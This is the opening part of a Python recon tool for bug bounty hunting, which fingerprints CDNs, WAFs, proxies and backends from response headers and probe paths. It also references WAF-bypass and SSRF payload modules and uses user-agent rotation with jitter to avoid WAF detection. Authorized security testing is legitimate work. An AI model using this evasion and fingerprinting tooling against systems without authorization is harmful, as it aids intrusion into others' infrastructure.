#!/usr/bin/env python3
"""
Application Stack Traceroute v4.1.0 | Intelligent Reconstruction
Next-Generation Infrastructure Analysis with Progressive Discovery

FEATURES:
- Progressive stack reconstruction with header timeline analysis
- Adaptive fingerprinting based on discovered components
- Confidence scoring system for accurate identification
- Intelligent bypass generation targeting real forbidden endpoints
- Full correlation: CDN→WAF→LB→Proxy→Backend
- JSON export for orchestration tools

AUTHOR: Rewritten from scratch for bug bounty hunting
LICENSE: Use responsibly - authorized testing only
"""

import requests
import asyncio
import json
import math
import time
import base64
import urllib.parse
import re
import random
import string
import threading
import gzip
import hashlib
import os
from datetime import datetime
from urllib.parse import urlparse
from typing import Dict, List, Optional, Tuple
from core.paths import RESULTS_BASE_STR, ensure_results_base
from core import bypass_types
from core import __version__
from core.http_session import TimeoutSession
from core.tools.oob import build_ssrf_payloads, get_default_oob_provider
import urllib3
import warnings

# Import advanced modules
try:
    from core.engines.advanced_bypass_engine import (
        ResponseDifferentialAnalyzer,
        BayesianBypassInference,
        BypassConfidence
    )
    from core.engines.semantic_bypass_engine import (
        SemanticBypassEngine,
        AttackVector,
        EvolutionaryMutationEngine,
        AnchorTagMutationEngine
    )
    from core.engines.graph_attack_planner import (
        GraphAttackPlanner,
        AttackCategory
    )
    from core.engines.intelligent_bypass_validator import (
        IntelligentBypassValidator,
        ValidationConfidence
    )
    ADVANCED_MODULES_AVAILABLE = True
except ImportError as e:
    ADVANCED_MODULES_AVAILABLE = False
    print(f"⚠️  Advanced modules not available - using standard tests only ({e})")

# SQLite Learning System
try:
    from core.learning.learning_db import LearningDB, _hash_target, _build_stack_signature
    LEARNING_DB_AVAILABLE = True
except ImportError:
    LEARNING_DB_AVAILABLE = False

# Optional debug logger (same module used by the crawler)
try:
    from core.debug_logger import DebugLogger, DebugSession
    DEBUG_LOGGER_AVAILABLE = True
except ImportError:
    try:
        import sys as _sys
        from pathlib import Path as _Path
        _parent = str(_Path(__file__).parent.parent)
        if _parent not in _sys.path:
            _sys.path.insert(0, _parent)
        from debug_logger import DebugLogger, DebugSession
        DEBUG_LOGGER_AVAILABLE = True
    except ImportError:
        DEBUG_LOGGER_AVAILABLE = False

# Suppress SSL warnings for security testing
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
warnings.filterwarnings('ignore', message='Unverified HTTPS request')


class RateLimiter:
    """Rate limiter with jitter to prevent overwhelming target servers and avoid WAF detection"""

    def __init__(self, requests_per_second: float = 2.0, jitter: float = 0.3):
        self.delay = 1.0 / requests_per_second
        self.jitter = jitter  # Random jitter factor (0.0 - 1.0)
        self.last_request = 0
        self.lock = threading.Lock()

    def _jittered_delay(self) -> float:
        """Calculate delay with random jitter to avoid detection patterns"""
        base = self.delay
        if self.jitter > 0:
            base += random.uniform(0, self.delay * self.jitter)
        return base

    def wait(self):
        """Wait if necessary to respect rate limit with jitter"""
        with self.lock:
            elapsed = time.time() - self.last_request
            target_delay = self._jittered_delay()
            if elapsed < target_delay:
                time.sleep(target_delay - elapsed)
            self.last_request = time.time()


# Expanded User-Agent pool for rotation (modern browsers across platforms)
USER_AGENT_POOL = [
    # Chrome - Windows
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
    # Chrome - macOS
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    # Chrome - Linux
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    # Firefox - Windows
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
    # Firefox - macOS
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14.2; rv:121.0) Gecko/20100101 Firefox/121.0',
    # Firefox - Linux
    'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
    # Edge
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    # Safari - macOS
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
    # Safari - iOS
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
]


def get_random_user_agent() -> str:
    """Get a random User-Agent string from the pool"""
    return random.choice(USER_AGENT_POOL)


class ProgressiveStackAnalyzer:
    """
    Analyzes infrastructure stack progressively using header timeline,
    behavioral testing, and timing analysis for accurate reconstruction.
    """

    # Maps known component aliases to a canonical technology family.
    # Used to deduplicate layers that represent the same technology detected
    # via different fingerprint categories (e.g. nodejs vs nodejs_express).
    _TECH_FAMILY: Dict[str, str] = {
        # Node.js / Express
        'nodejs_express': 'nodejs', 'express': 'nodejs',
        # Ruby
        'rails': 'ruby_on_rails', 'ruby_on_rails': 'ruby_on_rails',
        # Python
        'django': 'python_django', 'python_django': 'python_django',
        'flask': 'python_flask',
        # PHP
        'laravel': 'php_laravel', 'php_laravel': 'php_laravel',
        # Java
        'spring': 'java_spring', 'spring_boot': 'java_spring', 'java_spring': 'java_spring',
        # .NET
        'aspnet': 'dotnet', 'aspnet_core': 'dotnet', 'dotnet': 'dotnet',
        # Imperva / Incapsula — same vendor
        'imperva': 'imperva', 'imperva_incapsula': 'imperva', 'imperva_waf': 'imperva',
        # Cloudflare — CDN, WAF, Cache, Workers are all one vendor hop
        'cloudflare': 'cloudflare',
        'cloudflare_waf': 'cloudflare',
        'cloudflare_cache': 'cloudflare',
        'cloudflare_workers': 'cloudflare',
        'cloudflare_cdn': 'cloudflare',
        'cloudflare_pages': 'cloudflare',
        # Akamai
        'akamai': 'akamai', 'akamai_waf': 'akamai', 'akamai_cdn': 'akamai',
        'akamai_kona': 'akamai',
        # Fastly
        'fastly': 'fastly', 'fastly_shield': 'fastly',
        # nginx — proxy and reverse-proxy are the same binary
        'nginx': 'nginx', 'nginx_proxy': 'nginx', 'nginx_ingress': 'nginx',
        # Apache
        'apache': 'apache', 'apache_traffic_server': 'apache',
        # HAProxy
        'haproxy': 'haproxy',
        # Varnish
        'varnish': 'varnish',
        # Squid
        'squid': 'squid',
        # AWS
        'aws_cloudfront': 'aws_cloudfront',
        'aws_alb': 'aws_lb', 'aws_nlb': 'aws_lb', 'aws_elb': 'aws_lb',
        # GCP
        'gcp_lb': 'gcp_lb', 'gcp_cloud_armor': 'gcp_lb',
        # Citrix / NetScaler
        'citrix_netscaler': 'citrix_netscaler', 'citrix_netscaler_lb': 'citrix_netscaler',
        'netscaler': 'citrix_netscaler',
        # F5
        'f5_big_ip': 'f5', 'f5_asm': 'f5', 'f5': 'f5',
    }

    def __init__(self, target_url: str):
        self.target_url = target_url.rstrip('/')
        self.parsed_url = urlparse(target_url)
        self.session = TimeoutSession()
        self.session.verify = False

        # Rate limiter to prevent overwhelming target
        self.rate_limiter = RateLimiter(requests_per_second=3.0)

        # Stack reconstruction data
        self.stack = {
            'layers': [],           # Ordered list of discovered layers
            'timeline': [],         # Header processing timeline
            'confidence': {},       # Confidence scores per component
            'correlations': []      # Layer relationships
        }

        # Fingerprint data (YOU will populate this)
        self.fingerprints = self.initialize_fingerprints()

        # Compiled regex cache for performance
        self.regex_cache = {}
        
    def initialize_fingerprints(self) -> Dict:
        """
        Initialize comprehensive fingerprint signatures for all stack types.
        Optimized from v2.8 refactored - only essential patterns.
        """
        return {
            'cdn_detection': {
                'cloudflare': {
                    'headers': ['cf-ray', 'cf-cache-status', 'cf-request-id', 'cf-connecting-ip'],
                    'body_patterns': ['cloudflare', 'cf-ray', 'ray id:', 'checking your browser'],
                    'behavioral_paths': ['/cdn-cgi/trace', '/cdn-cgi/'],
                    'timing_signature': {'avg_ms': 30, 'jitter': 15}
                },
                'aws_cloudfront': {
                    'headers': ['x-amz-cf-id', 'x-amz-cf-pop', 'x-amzn-trace-id'],
                    'body_patterns': ['cloudfront', 'generated by cloudfront'],
                    'behavioral_paths': [],
                    'timing_signature': {'avg_ms': 40, 'jitter': 20}
                },
                'fastly': {
                    'headers': ['x-served-by', 'x-cache-hits', 'fastly-debug-digest', 'x-timer'],
                    'body_patterns': ['fastly error', 'varnish', 'fastly shield'],
                    'behavioral_paths': [],
                    'timing_signature': {'avg_ms': 35, 'jitter': 18}
                },
                'akamai': {
                    'headers': ['akamai-origin-hop', 'akamai-cache-status', 'true-client-ip'],
                    'body_patterns': ['akamai', 'reference #', 'ghost ip'],
                    'behavioral_paths': [],
                    'timing_signature': {'avg_ms': 45, 'jitter': 22}
                },
                'azure_cdn': {
                    'headers': ['x-azure-ref', 'x-msedge-ref', 'x-azure-fdid'],
                    'body_patterns': ['azure cdn', 'microsoft azure'],
                    'behavioral_paths': [],
                    'timing_signature': {'avg_ms': 50, 'jitter': 25}
                },
                'maxcdn': {
                    'headers': ['x-maxcdn-pop', 'x-sp-edge-pop'],
                    'body_patterns': ['maxcdn', 'netdna', 'stackpath'],
                    'behavioral_paths': [],
                    'timing_signature': {'avg_ms': 40, 'jitter': 20}
                }
            },

            'waf_detection': {
                'cloudflare_waf': {
                    'headers': ['cf-ray', 'cf-mitigated'],
                    'body_patterns': ['cloudflare', 'ray id:', 'error 1020', 'error 1006', 'ddos protection'],
                    'response_codes': [403, 503, 520]
                },
                'aws_waf': {
                    'headers': ['x-amzn-waf-action', 'x-amz-apigw-id', 'x-amzn-requestid'],
                    'body_patterns': ['aws waf', 'forbidden', 'request blocked'],
                    'response_codes': [403]
                },
                'modsecurity': {
                    'headers': ['mod_security', 'modsec'],
                    'body_patterns': ['mod_security', 'modsecurity', 'modsec', 'not acceptable', 'this error was generated by mod_security'],
                    'response_codes': [403, 406, 501]
                },
                'imperva': {
                    'headers': ['x-iinfo', 'incap-ses', 'visid_incap'],
                    'body_patterns': ['incapsula', 'imperva', 'access denied', 'unauthorized access'],
                    'response_codes': [403]
                },
                'sucuri': {
                    'headers': ['x-sucuri-id', 'x-sucuri-cache', 'x-sucuri-block'],
                    'cookies': ['sucuri_cloudproxy_uuid_'],
                    'body_patterns': ['sucuri', 'access denied', 'blocked by sucuri'],
                    'error_pages': ['access denied', 'questions?'],
                    'response_codes': [403]
                },
                'f5_asm': {
                    'headers': ['x-wa-info', 'x-cnection', 'x-f5-bigip', 'f5-bigip', 'bigip'],
                    'body_patterns': ['f5', 'bigip', 'the requested url was rejected', 'request rejected'],
                    'response_codes': [403, 406]
                },
                'barracuda': {
                    'headers': ['x-barracuda-url', 'x-barra-counter'],
                    'body_patterns': ['barracuda', 'bnsv', 'barra', 'blocked by barracuda'],
                    'response_codes': [403, 404]
                },
                'fortinet': {
                    'headers': [],
                    'body_patterns': ['fortigate', 'fortiweb', 'fortigate waf'],
                    'response_codes': [403]
                },
                'naxsi': {
                    'headers': [],
                    'body_patterns': ['naxsi', 'unusual url', 'blocked by naxsi'],
                    'response_codes': [403]
                },
                'azure_waf': {
                    'headers': ['x-azure-ref', 'x-msedge-ref'],
                    'body_patterns': ['applicationgateway', 'azure waf'],
                    'response_codes': [403]
                },
                'citrix_netscaler': {
                    'headers': ['ns_af', 'citrix-transactionid', 'citrix_ns_id', 'netscaler'],
                    'body_patterns': ['citrix', 'netscaler', 'access denied'],
                    'response_codes': [403]
                },
                'paloalto': {
                    'headers': [],
                    'body_patterns': ['palo alto', 'pan-os', 'blocked by policy'],
                    'response_codes': [403]
                },
                'checkpoint': {
                    'headers': [],
                    'body_patterns': ['checkpoint', 'fw-1', 'access denied'],
                    'response_codes': [403]
                },
                'akamai': {
                    'headers': ['akamai-origin-hop', 'akamai-transformed', 'x-akamai-transformed'],
                    'response_codes': [403, 429],
                    'body_patterns': ['akamai', 'reference #', 'akamai ghost'],
                },
                'imperva_incapsula': {
                    'headers': ['x-iinfo', 'x-cdn'],
                    'response_codes': [403, 406, 429],
                    'body_patterns': ['incapsula', 'imperva', 'request unsuccessful'],
                },
                'fortinet_fortiweb': {
                   'headers': ['x-forwarded-for'],
                    'response_codes': [403],
                    'body_patterns': ['fortinet', 'fortigate', 'fortiweb', 'blocked by fortinet'],
                },
                'checkpoint_cloudguard': {
                    'headers': ['cp_session_id'],
                    'response_codes': [403],
                    'body_patterns': ['checkpoint', 'cloudguard', 'access denied'],
                },
                # Open Source WAFs
                'nginx_naxsi': {
                    'headers': ['naxsi/waf'],
                    'response_codes': [403, 418],
                    'body_patterns': ['naxsi', 'unusual request'],
                },

                    # Specialized/Security-focused WAFs
                    'wordfence': {
                        'headers': [],
                        'cookies': ['wfwaf-authcookie'],
                        'response_codes': [403, 503],
                        'body_patterns': ['wordfence', 'generated by wordfence'],
                        'error_pages': ['this response was generated by wordfence', 'your access to this site']
                    },
                    'wallarm': {
                        'headers': ['x-wallarm-mode'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['wallarm', 'blocked by wallarm'],
                        'error_pages': ['request blocked']
                    },
                    'radware': {
                        'headers': ['x-defended-by', 'x-rdwr-', 'x-radware'],
                        'cookies': ['rdx'],
                        'response_codes': [403],
                        'body_patterns': ['radware', 'application firewall', 'appwall'],
                        'error_pages': ['unauthorized request blocked']
                    },
                    'edgecast': {
                        'headers': ['server: ecs'],
                        'cookies': [],
                        'response_codes': [403, 400],
                        'body_patterns': ['edgecast', 'unauthorized request'],
                        'error_pages': ['unauthorized request']
                    },
                    'alert_logic': {
                        'headers': ['al_sess', 'al_lb'],
                        'cookies': ['al_sess'],
                        'response_codes': [403],
                        'body_patterns': ['alert logic', 'alertlogic'],
                        'error_pages': ['access denied']
                    },
                    'approach': {
                        'headers': ['approach'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['approach', 'blocked by approach'],
                        'error_pages': ['blocked by approach']
                    },
                    'armor': {
                        'headers': ['armor'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['armor defense'],
                        'error_pages': ['blocked by armor']
                    },
                    'aws_elb': {
                        'headers': ['awsalb', 'awsalbcors'],
                        'cookies': ['awsalb', 'awsalbcors'],
                        'response_codes': [403, 503],
                        'body_patterns': ['aws', 'application load balancer'],
                        'error_pages': ['service temporarily unavailable']
                    },
                    'baidu_yunjiasu': {
                        'headers': ['yunjiasu-nginx'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['yunjiasu', 'baidu'],
                        'error_pages': ['blocked by yunjiasu']
                    },
                    'bekchy': {
                        'headers': ['bekchy - backend server'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['bekchy'],
                        'error_pages': ['blocked by bekchy']
                    },
                    'binarysec': {
                        'headers': ['binarysec'],
                        'cookies': [],
                        'response_codes': [403, 400],
                        'body_patterns': ['binarysec', 'blocked by binarysec'],
                        'error_pages': ['request blocked by binarysec']
                    },
                    'blockdos': {
                        'headers': ['blockdos.net'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['blockdos', 'you have been blocked'],
                        'error_pages': ['you have been blocked']
                    },
                    'cerber': {
                        'headers': [],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['cerber security', 'access denied'],
                        'error_pages': ['we are sorry, but this page is blocked', 'cerber security']
                    },
                    'chinacache': {
                        'headers': ['powered-by-chinacache'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['chinacache'],
                        'error_pages': ['blocked by chinacache']
                    },
                    'cloudbric': {
                        'headers': ['x-cloudbric-request-id'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['cloudbric', 'blocked by cloudbric'],
                        'error_pages': ['malicious/abnormal request blocked']
                    },
                    'comodo': {
                        'headers': ['protected-by', 'server: cwaf'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['comodo', 'protected by comodo waf'],
                        'error_pages': ['access denied']
                    },
                    'deny_all': {
                        'headers': ['sessioncookie'],
                        'cookies': ['sessioncookie'],
                        'response_codes': [403],
                        'body_patterns': ['denyall', 'condition intercepted'],
                        'error_pages': ['condition intercepted']
                    },
                    'dotdefender': {
                        'headers': ['x-dotdefender-denied'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['dotdefender', 'applicure dotdefender'],
                        'error_pages': ['dotdefender blocked your request']
                    },
                    'hyperguard': {
                        'headers': ['hyperguard'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['hyperguard', 'unauthorized request blocked'],
                        'error_pages': ['unauthorized request blocked']
                    },
                    'jiasule': {
                        'headers': ['jiasule-waf'],
                        'cookies': ['jsluid', '__jsluid'],
                        'response_codes': [403, 400],
                        'body_patterns': ['jiasule', 'static.jiasule.com'],
                        'error_pages': ['notice-jiasule']
                    },
                    'knownsec': {
                        'headers': ['ks-waf'],
                        'cookies': [],
                        'response_codes': [403, 555],
                        'body_patterns': ['knownsec', 'ks-waf', 'blocked by knownsec'],
                        'error_pages': ['request denied by knownsec']
                    },
                    'malcare': {
                        'headers': [],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['malcare', 'firewall', 'blocked by malcare'],
                        'error_pages': ['blocked because of malicious activities']
                    },
                    'newdefend': {
                        'headers': ['newdefend'],
                        'cookies': [],
                        'response_codes': [403, 412],
                        'body_patterns': ['newdefend', 'request blocked'],
                        'error_pages': ['request blocked']
                    },
                    'nsfocus': {
                        'headers': ['nsfocus'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['nsfocus', 'blocked by nsfocus'],
                        'error_pages': ['blocked by nsfocus waf']
                    },
                    'palo_alto': {
                        'headers': ['server: pa-vm'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['palo alto', 'pan-os'],
                        'error_pages': ['access denied']
                    },
                    'profense': {
                        'headers': ['profense'],
                        'cookies': [],
                        'response_codes': [403, 406],
                        'body_patterns': ['profense', 'plixer'],
                        'error_pages': ['request blocked by profense']
                    },
                    'reblaze': {
                        'headers': ['rbzid'],
                        'cookies': ['rbzid'],
                        'response_codes': [403],
                        'body_patterns': ['reblaze', 'current request blocked'],
                        'error_pages': ['current request blocked']
                    },
                    'safe3': {
                        'headers': ['safe3waf'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['safe3', 'safe3 web application firewall'],
                        'error_pages': ['safe3 web application firewall']
                    },
                    'safedog': {
                        'headers': ['server: safedog', 'safedog'],
                        'cookies': ['safedog-flow-item'],
                        'response_codes': [403, 404, 405],
                        'body_patterns': ['safedog', 'wangzhan', '404 not found'],
                        'error_pages': ['404 not found']
                    },
                    'secupress': {
                        'headers': [],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['secupress', 'blocked by secupress'],
                        'error_pages': ['cool, you are totally forbidden']
                    },
                    'securi': {
                        'headers': ['x-sucuri-id'],
                        'cookies': ['sucuri_cloudproxy_uuid'],
                        'response_codes': [403],
                        'body_patterns': ['sucuri', 'cloudproxy'],
                        'error_pages': ['access denied']
                    },
                    'senginx': {
                        'headers': ['senginx'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['senginx', 'blocked by senginx'],
                        'error_pages': ['blocked by senginx']
                    },
                    'shadow_daemon': {
                        'headers': ['shadowd_ui'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['shadowd', 'shadow daemon'],
                        'error_pages': ['request blocked by shadow daemon']
                    },
                    'shieldsecurity': {
                        'headers': [],
                        'cookies': ['icwp-wpsf'],
                        'response_codes': [403],
                        'body_patterns': ['shield security', 'icwp'],
                        'error_pages': ['you were blocked by the shield']
                    },
                    'sonicwall': {
                        'headers': ['sonicwall'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['sonicwall', 'this request is blocked'],
                        'error_pages': ['this request is blocked by sonicwall']
                    },
                    'sophos': {
                        'headers': ['spdy'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['sophos', 'blocked by sophos', 'sophos utm'],
                        'error_pages': ['blocked by sophos utm']
                    },
                    'stingray': {
                        'headers': ['x-mapping'],
                        'cookies': [],
                        'response_codes': [403, 500],
                        'body_patterns': ['stingray', 'riverbed stingray'],
                        'error_pages': ['request rejected']
                    },
                    'tencent_cloud': {
                        'headers': ['server: tencent-cls'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['tencent', 'qcloud'],
                        'error_pages': ['blocked by tencent cloud waf']
                    },
                    'usp_secure_entry': {
                        'headers': ['usp-se'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['usp secure entry server'],
                        'error_pages': ['request denied by usp secure entry server']
                    },
                    'varnish': {
                        'headers': ['x-varnish'],  # via rimosso: non discriminante per WAF
                        'cookies': [],
                        'response_codes': [403, 503],
                        'body_patterns': ['varnish', 'guru meditation'],
                        'error_pages': ['guru meditation', 'varnish cache server']
                    },
                    'webknight': {
                        'headers': ['webknight'],
                        'cookies': [],
                        'response_codes': [403, 999],
                        'body_patterns': ['webknight', 'http error 999', 'blocked by webknight'],
                        'error_pages': ['blocked by webknight']
                    },
                    'yundun': {
                        'headers': ['server: yundun'],
                        'cookies': ['yunsuo_session'],
                        'response_codes': [403],
                        'body_patterns': ['yundun', 'blocked by yundun'],
                        'error_pages': ['blocked by yundun']
                    },
                    'zenedge': {
                        'headers': ['x-zen-fury'],
                        'cookies': [],
                        'response_codes': [403],
                        'body_patterns': ['zenedge', 'request blocked'],
                        'error_pages': ['request has been blocked']
                    }

            },

            'load_balancer_detection': {
                'haproxy': {
                    'headers': ['x-haproxy', 'x-haproxy-server-state'],
                    'body_patterns': ['haproxy', 'statistics report for haproxy'],
                    'behavioral_paths': ['/haproxy?stats']
                },
                'nginx_lb': {
                    'headers': ['x-nginx-lb', 'x-upstream-addr', 'x-upstream-status'],
                    'body_patterns': ['nginx', 'nginx load balancer'],
                    'behavioral_paths': ['/nginx_status']
                },
                'aws_alb': {
                    'headers': ['x-amzn-trace-id', 'x-amzn-requestid'],
                    'body_patterns': ['application load balancer', 'aws alb'],
                    'behavioral_paths': []
                },
                'aws_elb': {
                    'headers': ['x-amzn-elb-id'],
                    'body_patterns': ['elastic load balancing'],
                    'behavioral_paths': []
                },
                'azure_lb': {
                    'headers': ['x-azure-ref', 'x-azure-socketid'],
                    'body_patterns': ['azure load balancer'],
                    'behavioral_paths': []
                },
                'gcp_lb': {
                    'headers': [],
                    'via_patterns': ['1.1 google', '1.1 gfe', 'gfe'],
                    'body_patterns': ['google cloud load balancer', 'gclb'],
                    'behavioral_paths': []
                },
                'f5_bigip': {
                    'headers': ['x-wa-info'],
                    'body_patterns': ['f5 networks', 'bigip'],
                    'behavioral_paths': []
                },
                'citrix_netscaler_lb': {
                    'headers': ['ns_af'],  # via rimosso: troppo generico
                    'body_patterns': ['netscaler'],
                    'behavioral_paths': []
                }
            },

            'proxy_detection': {
                'varnish': {
                    'headers': ['x-varnish'],  # via rimosso: usato da Fastly, Varnish, molti altri
                    'via_patterns': ['varnish'],
                    'body_patterns': ['varnish', 'guru meditation'],
                    'behavioral_paths': ['/varnish-status']
                },
                'squid': {
                    'headers': ['x-squid-error', 'x-cache-lookup'],  # x-squid non standard; via rimosso
                    'via_patterns': ['squid'],
                    'body_patterns': ['squid', 'cache access denied'],
                    'behavioral_paths': []
                },
                'nginx_proxy': {
                    'headers': ['x-nginx-proxy'],  # via rimosso: nginx non si identifica via Via
                    'body_patterns': ['nginx'],
                    'behavioral_paths': []
                },
                'apache_traffic_server': {
                    'headers': ['x-ats-request-id', 'x-check-cacheable'],  # via rimosso
                    'via_patterns': ['traffic-server', 'ats/'],
                    'body_patterns': ['apache traffic server'],
                    'behavioral_paths': []
                },
                'traefik': {
                    'headers': ['x-traefik-request-id'],
                    'body_patterns': ['traefik'],
                    'behavioral_paths': ['/api', '/dashboard']
                },
                'envoy_proxy': {
                    'headers': ['x-envoy-upstream-service-time', 'x-envoy-decorator-operation'],
                    'body_patterns': ['envoy'],
                    'behavioral_paths': []
                }
            },

            'api_gateway_detection': {
                'kong': {
                    'headers': ['x-kong-proxy-latency', 'x-kong-upstream-latency',
                                'x-kong-request-id'],
                    # Via pattern: some kong setups expose "Via: 1.1 kong" (15 pts, not 40)
                    'via_patterns': ['kong'],
                    'body_patterns': ['kong', 'kong gateway'],
                    # Multiple behavioral paths give more coverage;
                    # /api /v1 /v2 are common API gateway entry points
                    'behavioral_paths': ['/api', '/v1', '/v2', '/health', '/status', '/'],
                },
                'aws_api_gateway': {
                    'headers': ['x-amzn-requestid', 'x-amzn-trace-id', 'x-amz-apigw-id'],
                    'body_patterns': ['missing authentication token', 'amazon api gateway'],
                    'behavioral_paths': []
                },
                'azure_apim': {
                    'headers': ['ocp-apim-trace', 'ocp-apim-subscription-key'],
                    'body_patterns': ['azure api management', 'apim'],
                    'behavioral_paths': []
                },
                'tyk': {
                    'headers': ['x-tyk-api-key', 'x-tyk-request-id'],
                    'body_patterns': ['tyk gateway', 'tyk'],
                    'behavioral_paths': []
                },
                'apigee': {
                    'headers': ['x-apigee'],
                    'body_patterns': ['apigee', 'error.type.oauth'],
                    'behavioral_paths': []
                },
                'zuul': {
                    'headers': ['x-zuul', 'x-netflix-zuul'],
                    'body_patterns': ['zuul', 'netflix zuul'],
                    'behavioral_paths': []
                },
                'ambassador': {
                    'headers': ['x-envoy-upstream-service-time'],
                    'body_patterns': ['ambassador', 'envoy'],
                    'behavioral_paths': []
                }
            },

            'service_mesh_detection': {
                'istio': {
                    'headers': ['x-envoy-upstream-service-time', 'x-istio-attributes', 'x-b3-traceid', 'x-b3-spanid'],
                    'body_patterns': ['envoy', 'istio', 'istio-proxy'],
                    'behavioral_paths': ['/stats/prometheus', '/ready', '/healthz/ready']
                },
                'linkerd': {
                    'headers': ['l5d-dst-service', 'l5d-success-class', 'x-linkerd-id'],
                    'body_patterns': ['linkerd', 'conduit'],
                    'behavioral_paths': []
                },
                'consul': {
                    'headers': ['x-consul-token'],
                    'body_patterns': ['consul', 'consul connect'],
                    'behavioral_paths': ['/v1/health']
                },
                'envoy': {
                    'headers': ['x-envoy-upstream-service-time', 'x-envoy-decorator-operation'],
                    'body_patterns': ['envoy proxy'],
                    'behavioral_paths': ['/server_info', '/stats']
                }
            },

            'serverless_detection': {
                'aws_lambda': {
                    'headers': ['x-amzn-requestid', 'x-amzn-trace-id', 'x-lambda-request-id'],
                    'body_patterns': ['lambda', 'function invocation'],
                    'behavioral_paths': []
                },
                'google_cloud_functions': {
                    'headers': ['function-execution-id', 'x-cloud-trace-context'],
                    'body_patterns': ['cloud functions'],
                    'behavioral_paths': []
                },
                'azure_functions': {
                    'headers': ['x-azure-requestid', 'x-ms-request-id'],
                    'body_patterns': ['azure functions'],
                    'behavioral_paths': []
                },
                'cloudflare_workers': {
                    # cf-ray / cf-cache-status identify Cloudflare's EDGE (present on
                    # every Cloudflare site), not Workers specifically — keying off
                    # them reported Workers on any Cloudflare site (F1/F8). Workers
                    # needs a Workers-specific signal.
                    'headers': ['cf-worker'],
                    'body_patterns': ['cloudflare workers', 'workers.dev'],
                    'behavioral_paths': []
                },
                'netlify_functions': {
                    'headers': ['x-nf-request-id', 'x-netlify'],
                    'body_patterns': ['netlify', 'netlify functions'],
                    'behavioral_paths': []
                },
                'vercel_functions': {
                    'headers': ['x-vercel-id', 'x-vercel-cache'],
                    'body_patterns': ['vercel', 'now.sh'],
                    'behavioral_paths': []
                }
            },

            'container_orchestration_detection': {
                'kubernetes': {
                    'headers': ['x-kubernetes', 'x-k8s', 'x-pod-name', 'x-namespace'],
                    'body_patterns': ['kubernetes', 'k8s'],
                    'behavioral_paths': ['/healthz', '/readyz', '/livez']
                },
                'docker': {
                    'headers': ['x-docker', 'x-container-id'],
                    'body_patterns': ['docker', 'container id'],
                    'behavioral_paths': []
                },
                'aws_ecs': {
                    'headers': ['x-ecs-task', 'x-amzn-trace-id'],
                    'body_patterns': ['ecs task', 'fargate'],
                    'behavioral_paths': []
                },
                'openshift': {
                    'headers': ['x-openshift-route'],
                    'body_patterns': ['openshift', 'red hat openshift'],
                    'behavioral_paths': ['/healthz']
                },
                'docker_swarm': {
                    'headers': ['x-docker-swarm', 'x-swarm-node'],
                    'body_patterns': ['docker swarm'],
                    'behavioral_paths': []
                },
                'nomad': {
                    'headers': ['x-nomad-alloc-id'],
                    'body_patterns': ['nomad', 'hashicorp nomad'],
                    'behavioral_paths': []
                }
            },

            'database_proxy_detection': {
                'pgbouncer': {
                    'headers': ['x-pgbouncer'],
                    'body_patterns': ['pgbouncer', 'postgres connection pool'],
                    'behavioral_paths': []
                },
                'mysql_proxy': {
